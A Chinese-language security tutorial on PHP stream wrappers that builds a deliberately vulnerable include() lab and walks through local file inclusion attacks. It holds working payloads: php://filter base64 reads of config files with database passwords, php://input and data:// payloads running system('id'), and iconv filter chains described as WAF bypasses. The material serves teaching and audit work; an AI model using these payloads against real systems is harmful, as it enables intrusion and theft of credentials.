PHP 流与封装协议
========================================

本节导学
----------------------------------------
学完这一节，你能列出目标上有哪些封装协议可用，能用 ``php://filter`` 在没有执行权限的情况下读出源码，并能判断某条伪协议链是被哪个配置项挡住的。
前置知识：文件包含与路径可控的含义见 ``vuln`` 章节；``phar://`` 的利用见 ``language/php/phar``。
真实工作中这项技能用在两处：审计时看到"参数直接进 include 或文件函数"就要评估协议面；实战里读源码、绕过滤、放大影响都靠它。

原理
----------------------------------------
流（streams）从 PHP 4.3 引入，是把"文件、网络、压缩数据、内存缓冲"抽象成统一接口的一层。封装协议（wrapper）就是这套接口上的协议前缀：``fopen('http://...')`` 与 ``fopen('/tmp/a')`` 走的是同一套函数，区别只在冒号前面的前缀。

生活化的类比：封装协议像快递公司的不同渠道。你交的是一件东西（路径字符串），公司按前缀决定走空运还是陆运（本地文件、网络、内存、压缩）。攻击面在于：业务以为你只能寄市内件（读本站文件），而你填了个国际单号（``http://`` 或 ``data://``），收件点却没核对前缀。

因果链压成一句：用户可控的路径字符串进入文件函数 → 前缀决定用哪个 wrapper → wrapper 由扩展注册，能力各不相同 → 只要某个 wrapper 能读远程或解码数据，就突破了"只读本地文件"的假设。

配置层面的两个开关：``allow_url_fopen`` 控制 ``http://``、``ftp://`` 这类远程 wrapper；``allow_url_include`` 控制它们能否用于 ``include``。流本身不受 ``allow_url_fopen`` 限制，但 ``php://input``、``php://stdin``、``php://memory``、``php://temp`` 在 include 场景下受 ``allow_url_include`` 约束。

分类与判断
----------------------------------------
按能力分四类，判据是"它能干什么"。
- 读本地：``file://``、``php://filter``、``php://fd``，判据是"路径可控且函数接受路径"，最稳。
- 读写内存与请求体：``php://input``、``php://stdin``、``php://memory``、``php://temp``，判据是"能控制请求体或脚本输入"。
- 走网络：``http://``、``ftp://``、``ssh2://``、``expect://``，判据是 ``allow_url_fopen`` 与外连能力。
- 包装其它资源：``phar://``、``zlib://``、``data://``、``glob://``、``rar://``、``ogg://``，判据是"目标加载了对应扩展"。

按 ``php://`` 子类型分三类。
- 标准流：``php://stdin`` 只读，``php://stdout`` 与 ``php://stderr`` 只写；它们引用的是复制出来的文件描述符，关掉不影响真正的 STDIN。
- 描述符：``php://fd/3`` 直接引用文件描述符 3，需要知道目标进程打开了什么。
- 临时流：``php://memory`` 全放内存，``php://temp`` 超过阈值（默认 2MB）落盘，阈值可用 ``/maxmemory:NN`` 调整，落盘位置与 ``sys_get_temp_dir()`` 一致。

按过滤器分四族，判据是"要变形还是要读源码"。
- 字符串：``string.rot13``、``string.toupper``、``string.tolower``、``string.strip_tags``（PHP 8.0 已移除）
- 转换：``convert.base64-encode``、``convert.base64-decode``、``convert.quoted-printable-encode``、``convert.quoted-printable-decode``、``convert.iconv.*``
- 压缩：``zlib.deflate``、``zlib.inflate``、``bzip2.compress``、``bzip2.decompress``
- 加密：``mcrypt.<cipher>`` 与 ``mdecrypt.<cipher>``，依赖 mcrypt 扩展（PHP 7.2 起移出核心）

前置知识速查
----------------------------------------
- 列出可用协议：``print_r(stream_get_wrappers());``，比背清单可靠。
- 列出可用过滤器：``print_r(stream_get_filters());``。
- ``php://filter`` 的三个参数：``resource`` 必填，``read`` 与 ``write`` 可选，多个过滤器用管道符 ``|`` 连接。
- ``php://input`` 的边界：``enctype="multipart/form-data"`` 时它无效，读不到内容。
- ``data://`` 的格式：``data://text/plain;base64,PAYLOAD``，等价于把内容直接写进 URL。
- ``glob://`` 的用途：``new DirectoryIterator('glob:///etc/*')`` 只列名字，常在 ``open_basedir`` 下用它做信息收集。

环境准备
----------------------------------------
- 起环境：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``。
- 制造一个 LFI 点：``<?php include($_GET['f']);`` 存成 ``lfi.php``。
- 准备一份"源码"：在被包含目录放一个 ``config.php``，内容含数据库口令，用来验证读取效果。
- 观察手段：``tail -f /var/log/apache2/error.log``，wrapper 不支持时会有明确报错。

第一步：确认哪些协议可用
----------------------------------------
::

    <?php print_r(stream_get_wrappers());

应看到：一个数组，``php``、``file``、``data``、``glob``、``phar`` 通常都在；``http`` 与 ``ftp`` 视 ``allow_url_fopen`` 而定；``expect`` 与 ``ssh2`` 需要额外扩展。

第二步：用 php://filter 读源码
----------------------------------------
直接 include 一个 PHP 文件会执行它，看不到源码；加过滤器后拿到的是编码后的字节流。
::

    http://TARGET/lfi.php?f=php://filter/convert.base64-encode/resource=config.php

应看到：页面输出一段 base64，解码后就是 ``config.php`` 的源码。判读要点：``resource`` 指的是真正要读的文件，过滤器只改变"读出来之后"的形态，所以它不会执行目标文件。

第三步：用 php://input 从请求体取代码
----------------------------------------
::

    curl -s "http://TARGET/lfi.php?f=php://input" --data-binary '<?php system("id"); ?>'

应看到：命令输出（需要 ``allow_url_include=On``）。判读要点：``--data-binary`` 保证请求体不被改写；用 ``-d`` 时某些客户端会追加换行或编码，导致 PHP 语法错。

第四步：用 data:// 把代码放进 URL
----------------------------------------
::

    http://TARGET/lfi.php?f=data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOz8+

应看到：与上一步相同的输出。判读要点：``PD9waHAgc3lzdGVtKCJpZCIpOz8+`` 解码是 ``<?php system("id");?>``；data 协议的 base64 部分不要 URL 再编码一次，否则会被当成字面量。

第五步：用过滤器链做变形与放大
----------------------------------------
::

    # rot13 过关键字匹配
    ?f=php://filter/read=string.rot13/resource=config.php

    # 多级过滤器串联，先解码再编码
    ?f=php://filter/read=convert.base64-decode|convert.base64-encode/resource=x.php

    # iconv 链：把任意字节转成合法 UTF-8，用来给"必须是文本"的接口喂数据
    ?f=php://filter/read=convert.iconv.UTF8.CSISO2022KR|convert.base64-encode/resource=config.php

应看到：每种组合都返回不同形态的内容。判读要点：``convert.iconv.*`` 的字符集组合极多，作用是改写字节，既可用于绕 WAF，也可用于构造"看上去是文本"的载荷。

第六步：确认边界与失败原因
----------------------------------------
::

    # 关掉远程协议后复验
    php -d allow_url_fopen=0 -d allow_url_include=0 -r 'var_dump(file_get_contents("http://example.com/"));'

    # 看 filter 是否还在（8.0 移除了 strip_tags）
    php -r 'var_dump(in_array("string.strip_tags", stream_get_filters()));'

应看到：第一条返回 false 并报 "http:// wrapper is disabled"；第二条在 8.0 上为 false。判读要点：失败文案直接告诉你被哪个开关挡住，比盲试快得多。

验证与判读
----------------------------------------
- 成功的硬证据是"读到了本该执行而不能读的内容"，比如源码里的口令。
- 失败先查三件事：``allow_url_fopen`` 与 ``allow_url_include`` 的值、目标是否加载了该扩展、路径里是否被追加了后缀（如 ``.php``）。
- 被追加后缀时，用 ``php://filter/.../resource=config`` 加 ``%00`` 只在极老版本有效，现代版本改用过滤器链截断。
- 输出乱码通常是编码问题，先加 ``convert.base64-encode`` 统一成 base64。

常见坑
----------------------------------------
- 现象：``php://filter`` 报 "failed to open stream"。原因：``resource`` 写成了绝对 URL，或过滤器名拼错，先用 ``stream_get_filters()`` 核对。
- 现象：``php://input`` 读到空。原因：请求用了 ``multipart/form-data``，这个 wrapper 在该编码下无效。
- 现象：``data://`` 不执行只显示内容。原因：走的是 ``file_get_contents`` 而不是 ``include``，仅 include 才执行。
- 现象：``glob://`` 报找不到 wrapper。原因：部分构建未启用，或 PHP 版本较新行为有变化。
- 现象：过滤器链报 "Unable to create filter"。原因：指定的字符集组合不存在，``convert.iconv.*`` 的写法必须是 ``A.B`` 两个真实字符集。
- 现象：读到的内容比预期短。原因：``string.strip_tags`` 之类过滤器会改写数据，去掉过滤器再看。

练习
----------------------------------------
1. 用一条请求读出 ``config.php`` 的源码，要求响应里不出现任何 PHP 标签
2. 目标 ``allow_url_include=Off``，只用 ``php://filter`` 完成源码读取，说明为什么仍可行
3. 构造一个三级过滤器链，先 rot13 再 base64 再压缩，验证输出并说明用途
4. 用 ``glob://`` 列出 ``/etc`` 下的文件名，说明这条通道的能力边界
5. 组合题：路径可控但被强制追加 ``.php`` 后缀，设计一条仍能读到目标文件的链

小结
----------------------------------------
原理：路径前缀决定 wrapper，wrapper 能力由扩展与配置决定，过滤器在读写时改写数据。
判据：``stream_get_wrappers`` 与 ``stream_get_filters`` 两个返回值就能画出可用面。
动作：先确认协议与开关，再用 filter 读源码，最后按报错文案逐个排除阻塞项。

参考链接
----------------------------------------
- `PHP: 支持的协议与封装协议 <https://www.php.net/manual/en/wrappers.php>`_
- `PHP: php:// 系列流 <https://www.php.net/manual/en/wrappers.php.php>`_
- `PHP: php://filter 与可用过滤器 <https://www.php.net/manual/en/filters.php>`_
- `PHP: 流函数参考 <https://www.php.net/manual/en/ref.stream.php>`_